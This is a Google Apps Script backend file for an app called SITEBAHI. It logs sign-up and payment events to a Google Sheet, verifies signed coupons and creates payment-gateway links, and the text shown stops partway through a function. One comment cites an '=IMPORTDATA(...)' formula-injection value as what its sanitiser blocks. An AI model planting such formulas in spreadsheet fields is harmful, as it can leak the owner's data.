/**
 * SITEBAHI — the owner's list, as a Google Sheet, and the piece that turns Pro
 * on by itself when somebody pays.
 *
 * WHAT THIS IS
 * A Google Apps Script web app with six jobs:
 *
 *   doPost                 a device says "somebody signed up / signed in / says
 *                          they paid". The row is appended to the sheet.
 *   doGet                  the owner's phone or PC asks for the list back, with
 *                          the owner key. The rows come out as JSON.
 *   doPost ?action=paylink a device asks for a payment page for one purchase.
 *                          This script prices it and asks the gateway to make one.
 *   doGet  ?action=paystatus  a device asks whether that purchase was paid. This
 *                          script asks the gateway and answers, signed.
 *   doGet  ?action=done    where the gateway sends the payer's browser after they
 *                          pay. A plain "go back to the app" page. It proves
 *                          nothing and is never trusted — see _donePage.
 *   doGet  ?action=paycheck  the owner, with the owner key, asks "are my gateway
 *                          credentials right?". Authenticates and reports. No
 *                          money moves, so it can be run before the first sale.
 *
 * The first two are free and need nothing but a Gmail account. The rest need a
 * payment gateway account — Cashfree, PhonePe or Razorpay, see the gateway
 * section — and they are what remove the human from the middle of a sale. Without
 * them the app still sells: the buyer types a UTR and the owner sends back an
 * activation code, exactly as before. Nothing here is required for the app to work.
 *
 * See docs/OWNER-BACKEND.md for the click-by-click deploy.
 *
 * WHY THE PRICE IS COMPUTED HERE AND NOT TAKEN FROM THE DEVICE
 * The amount arrives in the request, and it is used for one thing only: to
 * refuse the request if it disagrees with what this script works out. A patched
 * app asking for a ₹1 link for a year gets a refusal. The figure that is charged
 * is always the one computed here, from the month count and — if a coupon is
 * presented — from the coupon's own signature, which this script verifies with
 * the same secret the app signs it with.
 *
 * WHAT IT DELIBERATELY DOES NOT DO
 * It never receives a site, a day entry, a labour row or a rupee out of anybody's
 * ledger — the app does not send those, and this script would have nowhere to put
 * them. What arrives is who the account is, what happened, when, and for a
 * payment, how much and the reference. Nothing else.
 *
 * THE SECRETS, AND WHAT EACH ONE IS WORTH
 * SHARED_SECRET matches SITEBAHI_ACTIVATION_SECRET in the app. It is compiled
 * into every copy of the app, so anybody who takes an APK apart can extract it.
 * Checking it keeps crawlers and stray scanners out of the sheet. It is not proof
 * of who sent a row, and this file says so out loud rather than implying more.
 * For automatic activation it does one more job that is not optional: this script
 * signs its "yes, that was paid" with it, and the app refuses to switch Pro on
 * from an unsigned answer.
 *
 * OWNER_KEY is the opposite: it is not in the app at all. It lives here, in the
 * script's own properties, and is typed once into Master admin on the owner's
 * device. It is the only thing that can read the list back. A build handed to a
 * hundred users can write and cannot read.
 *
 * The GATEWAY SECRET — PHONEPE_CLIENT_SECRET, PHONEPE_SALT_KEY or
 * RAZORPAY_KEY_SECRET, whichever the account uses — is the one that matters most,
 * and the reason this script exists rather than the app talking to the gateway
 * directly: it can issue refunds and read every transaction on the account. It
 * stays here, in properties only the owner's Google account can see, and never
 * inside an APK.
 */

// --- what the script needs to know ----------------------------------------
// All read from Script Properties, so no value is ever in this file and none is
// in a screenshot of it. Project Settings > Script Properties.
//
//   OWNER_KEY            any long string you invent. This is what you type into
//                        Master admin to read your list.
//   SHARED_SECRET        the same value you build the app with
//                        (--dart-define=SITEBAHI_ACTIVATION_SECRET=...). Leave
//                        it unset and signature checking is skipped, which is
//                        fine while you are testing. Automatic activation needs
//                        it set.
//   MONTHLY_PAISE        optional. The price of one month, in paise. Defaults to
//                        399900 (₹3,999) — set it here if you change the price
//                        in the app so the two cannot drift apart.
//
// --- the gateway: fill in ONE of these four sets ---------------------------
//
// Cashfree. This is the one SITEBAHI is set up for: it onboards a sole
// proprietor on a PAN and a bank account, without a registered company.
// Cashfree dashboard > Developers > API Keys:
//
//   CASHFREE_APP_ID          the "App ID" / client id
//   CASHFREE_SECRET_KEY      the "Secret Key" beside it. Shown once — copy it then.
//   CASHFREE_ENV             optional, 'live' (default) or 'test'. 'test' points at
//                            sandbox.cashfree.com, so test keys can be proved with
//                            ?action=paycheck before any real money moves.
//   CASHFREE_BASE            optional override of the whole API base, for the day
//                            Cashfree moves it. Defaults are in _cfBase.
//   CASHFREE_API_VERSION     optional, defaults to 2023-08-01 (see _cfHeaders).
//   CASHFREE_FALLBACK_PHONE  optional. Cashfree makes customer_phone mandatory on
//                            a payment link and this app's checkout does not ask
//                            for one, so a placeholder goes in that field. It is
//                            never messaged — link_notify and auto reminders are
//                            both off — and the payer's real name and email do go
//                            through, so nothing is lost except a field in your own
//                            dashboard. Defaults to 9999999999.
//
// PhonePe, current dashboard ("PG Checkout v2" / API keys with a client id).
// This is the set most new PhonePe merchants are given. Business dashboard >
// Developer Settings > API Keys:
//
//   PHONEPE_CLIENT_ID       looks like SU2506... or TEST-M22...
//   PHONEPE_CLIENT_SECRET   the long secret shown next to it. Copy it when it is
//                           first shown; PhonePe will not show it again.
//   PHONEPE_CLIENT_VERSION  the "Client Version" on the same screen. Almost
//                           always 1 for live. Defaults to 1 if you leave it out.
//
// PhonePe, older dashboard ("Hermes" / salt key). If your screen shows a Salt Key
// and a Salt Index instead of a client id, use these:
//
//   PHONEPE_MERCHANT_ID     e.g. M22... or SITEBAHIONLINE
//   PHONEPE_SALT_KEY        the salt key (a UUID)
//   PHONEPE_SALT_INDEX      the number beside it, usually 1
//
// Razorpay, kept working so an account already set up does not have to be
// touched. Account & Settings > API keys:
//
//   RAZORPAY_KEY_ID
//   RAZORPAY_KEY_SECRET
//
// Set none of them and everything except automatic activation works exactly as
// before: the buyer pays by UPI and types a UTR, the owner sends a code back.
//
//   PHONEPE_ENV          optional, 'live' (default) or 'test'. 'test' points at
//                        PhonePe's sandbox hosts, so a test client id can be
//                        proved with ?action=paycheck before any real money.
//   PHONEPE_*_BASE       optional overrides, one per host. Set only if PhonePe
//                        moves a URL — see _ppHost for the names and defaults.
//                        This exists so a URL change is a paste in the dashboard
//                        rather than an edit to this file.
var PROPS = PropertiesService.getScriptProperties();
var SHEET_NAME = 'events';
var SALES_SHEET = 'payments';

/**
 * One script property, found even if its name or its value picked up whitespace.
 *
 * WHY THIS IS NOT PARANOIA. Every property on this script is put there by a
 * human pasting into two small boxes in a web form. A name typed as
 * `SHARED_SECRET ` with one trailing space, or a value copied out of a text file
 * with a newline on the end, looks *identical* in the Apps Script UI — the boxes
 * do not show whitespace and there is no validation. `getProperty('SHARED_SECRET')`
 * then returns null, and the failure is silent and severe: signature checking
 * turns itself off, and the endpoint starts accepting unsigned events from
 * anybody who has the URL.
 *
 * That is not a hypothetical. It happened on this project's own first set-up, and
 * it cost longer to find than it should have because nothing in the UI or in the
 * script's replies pointed at whitespace. So names are matched with whitespace
 * removed and case folded, and values are trimmed. No property here is ever
 * meant to carry leading or trailing space — not a key, not a secret, not
 * `live`/`test` — so there is nothing to lose by taking it off.
 *
 * See also `?action=propcheck&key=OWNER_KEY`, which reports what this function
 * can actually see without ever printing a value.
 */
var _PROP_CACHE = null;

/** Whitespace, including the invisible kinds a copy-paste drags along. */
var _BLANKS = /[\s\u00a0\u200b-\u200d\ufeff]/g;

function _propKey(name) {
  return String(name).replace(_BLANKS, '').toUpperCase();
}

function _prop(name) {
  if (!_PROP_CACHE) {
    _PROP_CACHE = {};
    var all = PROPS.getProperties() || {};
    for (var k in all) {
      if (Object.prototype.hasOwnProperty.call(all, k)) {
        // Trimmed with the same character set the name is matched on, so a
        // zero-width space on the end of a pasted secret cannot survive either.
        _PROP_CACHE[_propKey(k)] = String(all[k])
          .replace(/^[\s\u00a0\u200b-\u200d\ufeff]+/, '')
          .replace(/[\s\u00a0\u200b-\u200d\ufeff]+$/, '');
      }
    }
  }
  var v = _PROP_CACHE[_propKey(name)];
  return v === undefined || v === '' ? null : v;
}

/** Plan lengths the app offers. A request for any other month count is refused. */
var MONTHS_ALLOWED = [1, 3, 6, 12];
var DEFAULT_MONTHLY_PAISE = 399900;

/** The header row, and therefore the column order. Add to the end, never insert. */
var COLUMNS = [
  'at',       // millisecond timestamp from the user's device
  'when',     // the same moment, readable, in the sheet's timezone
  'event',    // signup | login | trialStarted | paymentClaimed | ...
  'account',  // the account id on that device
  'name',
  'email',
  'phone',
  'paise',    // amount, in paise, for the money events
  'rupees',   // the same amount as a number you can total in the sheet
  'utr',      // the payment reference the buyer typed
  'coupon',
  'via',      // 'email', 'reset-code', and so on
  'id',       // the event's own id — this is what makes a resend harmless
  'raw',      // the whole payload, so nothing is ever lost to a missing column
];

// ---------------------------------------------------------------------------
// receiving
// ---------------------------------------------------------------------------

function doPost(e) {
  var action = (e && e.parameter && e.parameter.action) || 'event';
  // Routed on a query parameter and not on the body, because the body is the
  // thing being signed and must not have to be parsed before it is trusted.
  if (action === 'paylink') return _payLink(e);
  if (action === 'resetmail') return _resetMail(e);
  if (action !== 'event') return _json({ ok: false, error: 'unknown-action' });

  var body = (e && e.postData && e.postData.contents) || '';
  if (!body) _reject('empty body');
  // Before the signature check, because the HMAC has to walk the whole body and
  // JSON.parse after it has to build the whole object. The app's largest event is
  // a few hundred bytes; ten times that is room to spare and still small enough
  // that a flood of them cannot spend this script's execution quota. Rejected the
  // same way as a bad signature — a real install never sends one.
  if (body.length > 8192) _reject('body too large');

  var sig = (e && e.parameter && e.parameter.sig) || '';
  if (!_signatureOk(body, sig)) _reject('bad signature');

  var event = JSON.parse(body);

  // Asked before the lock is taken, so that a flood is turned away cheaply
  // instead of queueing twenty processes that each hold the sheet in turn.
  var slow = _eventThrottle(event.account);
  if (slow) return _json(slow);

  // One writer at a time. Two devices posting in the same second would
  // otherwise both read the same last row and one of them would be lost.
  var lock = LockService.getScriptLock();
  lock.waitLock(20000);
  try {
    var sheet = _sheet();

    // An event carries its own id and the app retries until it is told the row
    // was written, so the same row can arrive twice — a phone that sent
    // successfully and lost the reply will send again. Dropping the duplicate
    // here is what keeps the owner's totals honest.
    if (event.id && _seen(sheet, event.id)) {
      return _json({ ok: true, duplicate: true });
    }
    sheet.appendRow(_row(event));
  } finally {
    lock.releaseLock();
  }
  // Counted after the append and outside the lock. A duplicate returns above
  // without ever reaching here, which is the point: a phone that lost a reply
  // and resent must not spend a second slot for a row that already exists.
  _eventCounted(event.account);
  return _json({ ok: true });
}

/**
 * How many events one account may write in an hour, and how many this script will
 * write in a day, before it starts answering "later".
 *
 * WHY THIS EXISTS AT ALL. The shared secret is compiled into the app, so anybody
 * who unpacks an APK can sign a valid event. There is nothing to be gained by
 * doing so: reading the owner's list needs OWNER_KEY, which is not in the app,
 * and no event grants anything to anybody. What it can do is fill the owner's
 * sheet with rows and spend this script's daily execution quota, which would take
 * the Master admin screen off the air for a day. That is the only real attack
 * here, and these two numbers are what bound it.
 *
 * The caps are set where no genuine install can reach them. A busy site writes a
 * few dozen events a day, and the largest honest burst is one outbox drain, which
 * the app itself caps well below 240.
 */
var EVENT_PER_ACCOUNT = 240;
var EVENT_WINDOW_MIN = 60;
var EVENT_PER_DAY = 3000;

/**
 * Whether this event may be written now. Null means yes; anything else is the
 * object to answer with, and the app will keep the row in its outbox and try it
 * again later rather than dropping it.
 *
 * Fails OPEN, and deliberately in the opposite direction from _resetMail. Script
 * cache is best-effort storage that can be evicted at any moment. When it cannot
 * be read the choice is between accepting an event that might be over a limit and
 * refusing a record of a real payment: too many rows is something the owner can
 * delete afterwards, and a sale that was never written down is gone. Reset mail
 * fails closed for the mirror-image reason — there, the thing being spent is the
 * owner's mail quota, and an unsent code is recoverable by asking them.
 */
function _eventThrottle(account) {
  var cache = null;
  try {
    cache = CacheService.getScriptCache();
  } catch (err) {
    return null;
  }
  if (!cache) return null;
  // Keyed by hash rather than by the account id. The cache is not a secret store,
  // and there is no reason for which installs are busy to be legible in it.
  if (Number(cache.get(_evKey(account)) || 0) >= EVENT_PER_ACCOUNT) {
    return { ok: false, error: 'throttled', retryMinutes: EVENT_WINDOW_MIN };
  }
  if (Number(cache.get(_evDayKey()) || 0) >= EVENT_PER_DAY) {
    // A whole day is longer than any client should sit still for, so this asks
    // for an hour and lets the app come back and be told again.
    return { ok: false, error: 'throttled', retryMinutes: EVENT_WINDOW_MIN };
  }
  return null;
}

function _evKey(account) {
  return 'ev:' + _shortHash(String(account || 'anon'));
}

/**
 * The daily counter's key carries the date, so yesterday's count can never be
 * mistaken for today's however long the entry happens to survive.
 */
function _evDayKey() {
  return 'evday:' + Utilities.formatDate(new Date(), 'Etc/GMT', 'yyyyMMdd');
}

/**
 * Records one written event against both counters. Called only after the row is
 * actually in the sheet.
 *
 * Both counters are re-put with a full TTL on every write rather than set once.
 * That is not laziness: 21600 seconds is the longest life the cache will accept,
 * so a counter set at midnight would expire mid-afternoon regardless, and the
 * date in the key is what actually makes the daily bucket a day.
 */
function _eventCounted(account) {
  var cache = null;
  try {
    cache = CacheService.getScriptCache();
  } catch (err) {
    return;
  }
  if (!cache) return;
  var mine = _evKey(account);
  cache.put(mine, String(Number(cache.get(mine) || 0) + 1), EVENT_WINDOW_MIN * 60);
  var day = _evDayKey();
  cache.put(day, String(Number(cache.get(day) || 0) + 1), 21600);
}

function _row(ev) {
  var at = Number(ev.at) || Date.now();
  var paise = Number(ev.paise);
  return COLUMNS.map(function (c) {
    switch (c) {
      case 'at': return at;
      case 'when': return new Date(at);
      case 'rupees': return isNaN(paise) ? '' : paise / 100;
      // Bigger cap: this one is meant to hold the whole payload, and truncating it
      // to a name's length would defeat the column. Still capped, because the
      // point of the cap is that a device cannot decide how large a cell is.
      case 'raw': return _cell(JSON.stringify(ev), 6000);
      // Everything else is a string a stranger typed into a form. _cell is what
      // keeps a name of "=IMPORTDATA(...)" a name instead of a formula that runs
      // when the owner opens the sheet.
      default: return _cell(ev[c]);
    }
  });
}

/**
 * Has this event id already been written? Only the id column is read.
 *
 * The look-back is bounded, and that is a considered trade rather than a
 * shortcut. A duplicate exists for one reason: a device delivered a row, lost the
 * reply, and sent it again — minutes later, or on the next launch. It is never
 * separated from the original by thousands of other people's events. Scanning the
 * whole column instead would mean reading every id ever written on every single
 * POST, so the cost of accepting a sign-up would grow with the size of the sheet
 * until it hit the six-minute execution limit and stopped accepting anything.
 * This way it is flat.
 */
var SEEN_LOOKBACK = 3000;

function _seen(sheet, id) {
  var last = sheet.getLastRow();
  if (last < 2) return false;
  var col = COLUMNS.indexOf('id') + 1;
  var from = Math.max(2, last - SEEN_LOOKBACK + 1);
  var ids = sheet.getRange(from, col, last - from + 1, 1).getValues();
  for (var i = 0; i < ids.length; i++) {
    if (String(ids[i][0]) === String(id)) return true;
  }
  return false;
}

// ---------------------------------------------------------------------------
// serving
// ---------------------------------------------------------------------------

function doGet(e) {
  try {
    var action = (e && e.parameter && e.parameter.action) || 'events';
    // Before the owner key check, deliberately: this one is asked by a buyer's
    // phone, which does not have the owner key and must never be given one. It
    // is safe because it answers about a single reference the caller already
    // knows, with a signature the caller cannot forge, and it changes nothing.
    if (action === 'paystatus') return _payStatus(e);
    // Also before the key check, and for the same reason: the browser that lands
    // here is the payer's, arriving from the gateway. It is an HTML full stop, not
    // an API, and it is told nothing it did not already know.
    if (action === 'done') return _donePage(e);
    // Before the key check too, and the reasoning is worth writing down because
    // "unauthenticated" always deserves one. A buyer's phone needs to know one
    // thing before it draws the checkout screen: is there a gateway behind this
    // endpoint at all? Without an answer the screen has to guess, and either
    // guess is wrong in a way the payer sees — offer a card button that errors
    // out, or hide a working gateway and make them type a UTR by hand. The
    // answer is a single boolean about the owner's own configuration. It names
    // no credential, no id, no secret and no amount, and it cannot be used to
    // move money or to learn anything about any buyer. So it is public.
    if (action === 'payready') return _payReady();
    if (action !== 'events' && action !== 'paycheck' && action !== 'propcheck') {
      return _json({ ok: false, error: 'unknown-action' });
    }

    var key = (e && e.parameter && e.parameter.key) || '';
    var expected = _prop('OWNER_KEY') || '';
    if (!expected) {
      return _json({ ok: false, error: 'OWNER_KEY is not set on this script.' });
    }
    if (!_equal(key, expected)) {
      // Named "refused" because Master admin turns exactly that into "That owner
      // key was refused" — a different problem from "nobody has signed up yet",
      // and it must not look the same on screen.
      return _json({ ok: false, error: 'refused' });
    }

    // Past the owner key, so this is the owner asking. Placed here rather than up
    // with paystatus deliberately: it reports what the gateway said about the
    // credentials, and that is a sentence nobody but the owner may read.
    if (action === 'paycheck') return _payCheck();
    // Same reasoning, and the same audience. This one exists because a property
    // that did not save is invisible in the Apps Script UI, and the consequence —
    // signature checking silently off — is the worst failure this script has.
    if (action === 'propcheck') return _propCheck();

    var limit = Math.min(Math.max(parseInt(e.parameter.limit, 10) || 500, 1), 5000);
    var sheet = _sheet();
    var last = sheet.getLastRow();
    if (last < 2) return _json({ events: [] });

    // Newest first, and only as many as were asked for — a sheet with three
    // years of sign-ins in it must not be shipped whole to a phone.
    var take = Math.min(limit, last - 1);
    var rows = sheet.getRange(last - take + 1, 1, take, COLUMNS.length).getValues();

    var out = [];
    for (var i = rows.length - 1; i >= 0; i--) out.push(_event(rows[i]));
    return _json({ events: out });
  } catch (err) {
    // A GET must always answer with JSON. Letting this throw would produce an
    // Apps Script HTML error page, and the owner would be told the endpoint did
    // not answer with JSON instead of being told what actually went wrong.
    return _json({ ok: false, error: String(err) });
  }
}

/**
 * A row back into the shape the app sent.
 *
 * `raw` is preferred when it is there, because it is exactly what the device
 * said. The columns are the fallback, which is what makes a row typed or edited
 * by hand in the sheet still readable.
 */
function _event(row) {
  var get = function (c) { return row[COLUMNS.indexOf(c)]; };
  var out = {};
  var raw = get('raw');
  if (raw) {
    try { out = JSON.parse(raw); } catch (ignored) { out = {}; }
  }
  ['id', 'event', 'account', 'name', 'email', 'phone', 'utr', 'coupon', 'via'].forEach(function (c) {
    var v = get(c);
    if (out[c] === undefined && v !== '' && v !== null) out[c] = String(v);
  });
  var at = Number(get('at'));
  if (!at) {
    var when = get('when');
    at = when instanceof Date ? when.getTime() : 0;
  }
  out.at = at;
  var paise = Number(get('paise'));
  if (!isNaN(paise) && get('paise') !== '') out.paise = paise;
  return out;
}

// ---------------------------------------------------------------------------
// taking money, and telling the truth about whether it arrived
// ---------------------------------------------------------------------------

/**
 * Makes (or re-uses) a payment page for one purchase.
 *
 * Answers 200 with `{ok:false, error:...}` on a refusal rather than throwing,
 * which is the opposite of what an *event* POST does — and deliberately. A
 * rejected event has to make the device keep the row and retry, so it throws to
 * force a 500. A rejected payment request has to reach the payer as a sentence
 * they can act on ("pay by UPI instead"), and retrying it forever would just
 * stall a person who is holding their phone waiting to buy something.
 */
function _payLink(e) {
  try {
    var body = (e && e.postData && e.postData.contents) || '';
    if (!body) return _json({ ok: false, error: 'empty body' });
    // Same cap and the same reason as doPost — before the HMAC, which would
    // otherwise be made to walk whatever was sent.
    if (body.length > 8192) return _json({ ok: false, error: 'body too large' });
    var sig = (e && e.parameter && e.parameter.sig) || '';
    if (!_paySignatureOk(body, sig)) return _json({ ok: false, error: 'bad signature' });

    var req = JSON.parse(body);
    var ref = String(req.ref || '');
    if (!ref) return _json({ ok: false, error: 'no-reference' });

    var months = Number(req.months);
    if (MONTHS_ALLOWED.indexOf(months) < 0) return _json({ ok: false, error: 'bad-months' });

    var priced = _priceFor(months, req.coupon, req.email);
    if (priced.problem) return _json({ ok: false, error: priced.problem });
    if (priced.paise <= 0) return _json({ ok: false, error: 'zero' });

    // The device's figure is compared, never used. Disagreement means one of the
    // two is wrong about the price, and charging either amount would be guessing.
    if (Number(req.paise) !== priced.paise) {
      return _json({ ok: false, error: 'amount-mismatch', paise: priced.paise });
    }

    var keys = _gwKeys();
    if (!keys) return _json({ ok: false, error: 'no-gateway' });

    // Attempt numbers, and why a purchase can have more than one page.
    //
    // Razorpay hands the same page back for a reference it has already seen, so
    // "Open again" is free and there is only ever one attempt. PhonePe cannot:
    // its status reply does not carry the checkout URL, and re-creating an order
    // id it already has is refused as a duplicate. So for PhonePe every "Open
    // again" has to mint a NEW order id under the same reference, and the sales
    // row counts them.
    //
    // The cost of that is honest: for a few minutes a payer can be holding two
    // live pages for one purchase and could pay both. Two things keep it small —
    // each page is created with a twenty-minute expiry, and the status query looks
    // at every recent attempt, so a second payment lands in the sheet as a
    // `dupPaid` the owner can refund rather than vanishing.
    var attempt = _saleAttempt(ref);

    if (_gwReusable(keys)) {
      // Re-use before create. Razorpay refuses a second link carrying a
      // reference_id it already has, and the app's "Open again" button — and any
      // payer who taps pay twice — must not hit that refusal.
      var found = _gwFindLink(keys, ref, attempt);
      if (found && found.status !== 'cancelled' && found.status !== 'expired') {
        return _json({ ok: true, url: found.short_url, id: found.id, paise: priced.paise, reused: true });
      }
    } else if (attempt > 0) {
      // Nothing to re-use, but there may be nothing left to sell either: if an
      // earlier attempt was already paid, answering with a fresh page invites a
      // second payment for a purchase that is done. The app is polling status
      // anyway, so `paid` here is all it needs.
      var already = _gwFindLink(keys, ref, attempt);
      if (already && already.status === 'paid') {
        return _json({ ok: true, paid: true, paise: priced.paise });
      }
    }

    var next = attempt + 1;
    // Written BEFORE the create, not after, and only for a provider that needs
    // it: the order id about to be sent is derived from this number, so if the
    // create succeeds and the write had been left until afterwards, a failed write
    // would leave a live page this script could never find again.
    if (!_gwReusable(keys)) _logSale(ref, '', priced, req, next);

    var made = _gwCreateLink(keys, {
      ref: ref,
      attempt: next,
      paise: priced.paise,
      months: months,
      name: String(req.name || ''),
      email: String(req.email || ''),
      account: String(req.account || ''),
      phone: String(req.phone || ''),
      coupon: priced.percent ? String(req.coupon || '') : '',
    });
    if (made.error) {
      if (made.duplicate) {
        // Two taps landing in the same instant: both looked, both found nothing,
        // one created it. Look once more before giving up — the page the other
        // request just made is the right answer to this one.
        var again = _gwFindLink(keys, ref, next);
        if (again && again.short_url && again.status !== 'cancelled' && again.status !== 'expired') {
          return _json({ ok: true, url: again.short_url, id: again.id, paise: priced.paise, reused: true });
        }
      }
      return _json({ ok: false, error: made.error });
    }

    _logSale(ref, made.id, priced, req, next);
    return _json({ ok: true, url: made.short_url, id: made.id, paise: priced.paise });
  } catch (err) {
    return _json({ ok: false, error: String(err) });
  }
}

/**
 * Answers whether one reference has been paid, and signs the answer.
 *
 * The signature is the whole point. The app will switch Pro on from a `paid`
 * here without anybody checking a bank statement, so `paid` has to be a sentence
 * only the holder of SHARED_SECRET could have written. With no secret set this
 * still answers honestly — and the app still refuses to act on it, and says so.
 */
function _payStatus(e) {
  try {
    var ref = String((e && e.parameter && e.parameter.ref) || '');
    if (!ref) return _json({ ok: false, error: 'no-reference' });
    var sig = (e && e.parameter && e.parameter.sig) || '';
    if (!_paySignatureOk(ref, sig)) return _json({ ok: false, error: 'bad signature' });

    var keys = _gwKeys();
    if (!keys) return _json({ ok: false, error: 'no-gateway' });

    var link = _gwFindLink(keys, ref, _saleAttempt(ref));
    if (!link) return _json({ ok: true, state: 'pending', paise: 0 });

    // Every provider's own vocabulary is flattened to these four by the gateway
    // layer below, and the layer is where the mapping is argued. Only 'paid' is
    // money in the account — a part payment is explicitly not it, and must not
    // open the paid tier.
    var state = link.status === 'paid' ? 'paid'
      : link.status === 'cancelled' ? 'cancelled'
      : link.status === 'expired' ? 'expired'
      : 'pending';

    var paise = Number(link.amount_paid || 0);
    var payId = _firstPaymentId(link);
    var out = { ok: true, state: state, paise: paise, paymentId: payId };
    if (state === 'paid') {
      var signed = _paySign('paystatus|' + ref + '|paid|' + paise + '|' + payId);
      if (signed) out.sig = signed;
      _markPaid(ref, payId, paise, link.attempt || 0);
    }
    return _json(out);
  } catch (err) {
    // A status query that throws would be read by the app as "endpoint down",
    // which is right: it retries, and a real payment is found on the next ask.
    return _json({ ok: false, error: String(err) });
  }
}

/** The gateway's id for the transaction that paid a link, or ''. */
function _firstPaymentId(link) {
  var list = link.payments || [];
  for (var i = 0; i < list.length; i++) {
    if (list[i] && list[i].status === 'captured') return String(list[i].payment_id || list[i].id || '');
  }
  return list.length && list[0] ? String(list[0].payment_id || list[0].id || '') : '';
}

// ---------------------------------------------------------------------------
// pricing — the figure that is actually charged
// ---------------------------------------------------------------------------

/**
 * What this purchase costs, worked out here from first principles.
 *
 * Returns `{paise, gross, percent, problem}`. A set `problem` means refuse: a
 * coupon that was presented and did not verify has to stop the sale, not quietly
 * become a full-price charge. A buyer who was promised half off and is charged
 * ₹3,999 will dispute it, and they will be right.
 */
function _priceFor(months, coupon, email) {
  var monthly = Number(_prop('MONTHLY_PAISE')) || DEFAULT_MONTHLY_PAISE;
  var gross = monthly * months;
  var code = String(coupon || '').trim();
  if (!code) return { paise: gross, gross: gross, percent: 0, problem: '' };

  // A coupon is signed over the buyer's address, so without the address there is
  // nothing to verify it against — and honouring it unverified is the one thing
  // this function exists to prevent.
  var who = String(email || '').trim().toLowerCase();
  if (!who) return { paise: gross, gross: gross, percent: 0, problem: 'coupon-needs-email' };

  var percent = _couponPercent(code, who);
  if (!percent) return { paise: gross, gross: gross, percent: 0, problem: 'coupon-refused' };

  // Math.round, matching AccountRepo._discountPaise's `.round()`. Both round a
  // half upwards for positive values, so the two cannot differ by the single
  // paisa that would fail the amount check on every discounted purchase.
  var discount = Math.round(gross * percent / 100);
  return { paise: gross - discount, gross: gross, percent: percent, problem: '' };
}

/**
 * Verifies a minted coupon and returns its percentage, or 0.
 *
 * A port of CouponMint.verify in lib/services/coupon_mint.dart, and it has to
 * stay a port. The twelve characters carry the percentage, the expiry day and a
 * 37-bit HMAC tag over both plus the buyer's email address; there is no list of
 * valid codes anywhere, here or in the app. That is what lets the app check a
 * coupon with no internet — and it is why this script can check the same code
 * itself instead of believing a device that says "this one is 50% off".
 *
 * The 60 bits are read as a STRING of bits, not accumulated into a number. A
 * JavaScript double holds 53 bits exactly; `value = value * 32 + i` would drop
 * the low end of the signature and make every real coupon fail here while
 * working perfectly in the app.
 */
function _couponPercent(code, email) {
  var ALPHABET = '0123456789ABCDEFGHJKMNPQRSTVWXYZ'; // Crockford: no I, L, O, U
  // The same folding _clean() does, for the same reason: somebody reading a code
  // off a WhatsApp message types O for 0 and l for 1, and refusing that is
  // refusing a paying customer over a font.
  var raw = String(code).trim().toUpperCase()
    .replace(/O/g, '0').replace(/[IL]/g, '1').replace(/U/g, 'V');
  var kept = '';
  for (var i = 0; i < raw.length; i++) {
    if (ALPHABET.indexOf(raw.charAt(i)) >= 0) kept += raw.charAt(i);
  }
  if (kept.length !== 12) return 0;

  var bits = '';
  for (var j = 0; j < kept.length; j++) {
    var five = ALPHABET.indexOf(kept.charAt(j)).toString(2);
    while (five.length < 5) five = '0' + five;
    bits += five;
  }
  var percent = parseInt(bits.substring(0, 7), 2);
  var days = parseInt(bits.substring(7, 23), 2);
  var tag = parseInt(bits.substring(23), 2); // 37 bits — inside a double, exactly
  if (!(percent >= 1 && percent <= 100)) return 0;

  var secret = _prop('SHARED_SECRET') || '';
  if (!secret) return 0; // cannot verify, therefore cannot honour
  // Normalised here as well as by the caller, because CouponMint.normaliseEmail is
  // part of what was signed: a stray capital or space in the address would fail
  // every code, and the failure would look like a bad coupon rather than a bad
  // trim. Doing it twice costs nothing.
  var who = String(email || '').trim().toLowerCase();
  if (_tag37('coupon-v1|' + who + '|' + percent + '|' + days, secret) !== tag) return 0;

  // Expiry, checked against the END of that UTC day. The app checks the end of
  // the day in the payer's own timezone, which east of Greenwich comes first — so
  // this is the more forgiving of the two, deliberately. Stricter here would mean
  // an app that grants the discount and a script that then refuses the sale.
  if (Date.now() > (days + 1) * 86400000) return 0;
  return percent;
}

/**
 * The low 37 bits of HMAC-SHA256, exactly as CouponMint._tag computes them: the
 * first eight bytes read big-endian, masked. Assembled in two halves because the
 * whole 64-bit value does not fit in a double, and `& 0xff` on every byte because
 * Apps Script hands them back signed.
 */
function _tag37(message, secret) {
  var b = Utilities.computeHmacSha256Signature(message, secret);
  var low32 = ((b[4] & 0xff) * 16777216) + ((b[5] & 0xff) << 16) + ((b[6] & 0xff) << 8) + (b[7] & 0xff);
  return ((b[3] & 0x1f) * 4294967296) + low32;
}

// ---------------------------------------------------------------------------
// the gateway
//
// Two providers, PhonePe and Razorpay, chosen by which credentials are present.
// No webhook, no callback endpoint, no server to run: this script asks two
// questions ("make me a page", "was it paid?") over plain HTTPS with the owner's
// own keys, which is why the whole backend can be a spreadsheet.
//
// WHY NO WEBHOOK, SAID PLAINLY
// A webhook would tell this script the instant money lands. It would also mean a
// URL that anything on the internet can POST "this was paid" to, and the only
// thing standing behind it would be a signature check — on an endpoint that,
// unlike the one below, cannot be turned off if it is ever got wrong. Polling
// asks the gateway directly and believes nothing it was not told by the gateway,
// so there is no forgeable path in at all. It costs a few seconds of the payer's
// time and it removes a whole class of attack. That is the trade, and it is the
// right way round for a one-person business.
//
// FOUR FUNCTIONS ARE THE WHOLE SEAM. Nothing above this line knows which company
// took the money, because each of them returns this script's shapes and not a
// provider's:
//
//   _gwKeys()                     -> {provider, ...} or null
//   _gwReusable(keys)             -> can this provider hand back a page it
//                                    already made? (PhonePe cannot. See _payLink.)
//   _gwCreateLink(keys, opts)     -> {short_url, id} or {error, duplicate?}
//   _gwFindLink(keys, ref, tries) -> {status, short_url, id, amount_paid,
//                                     payments, attempt} or null, where status is
//                                     one of paid | cancelled | expired | created
//
// To add a third provider, write those four cases and change nothing else.
// ---------------------------------------------------------------------------

/**
 * Which gateway this script is configured for, or null for none.
 *
 * Cashfree wins when more than one set is filled in, because that is the account
 * SITEBAHI is set up on. PhonePe and Razorpay stay supported so an account
 * already working keeps working. The two PhonePe generations are told apart by
 * which credentials exist rather than by a setting, so the owner pastes whatever
 * their dashboard showed them and this script works out the rest.
 */
function _gwKeys() {
  var cfId = (_prop('CASHFREE_APP_ID') || '').trim();
  var cfSecret = (_prop('CASHFREE_SECRET_KEY') || '').trim();
  // Both or neither, here and below. An id with no secret cannot authenticate
  // anything, and answering 'no-gateway' sends the payer to the UPI path that
  // does work rather than to an error.
  if (cfId && cfSecret) return { provider: 'cashfree', id: cfId, secret: cfSecret };

  var ppId = (_prop('PHONEPE_CLIENT_ID') || '').trim();
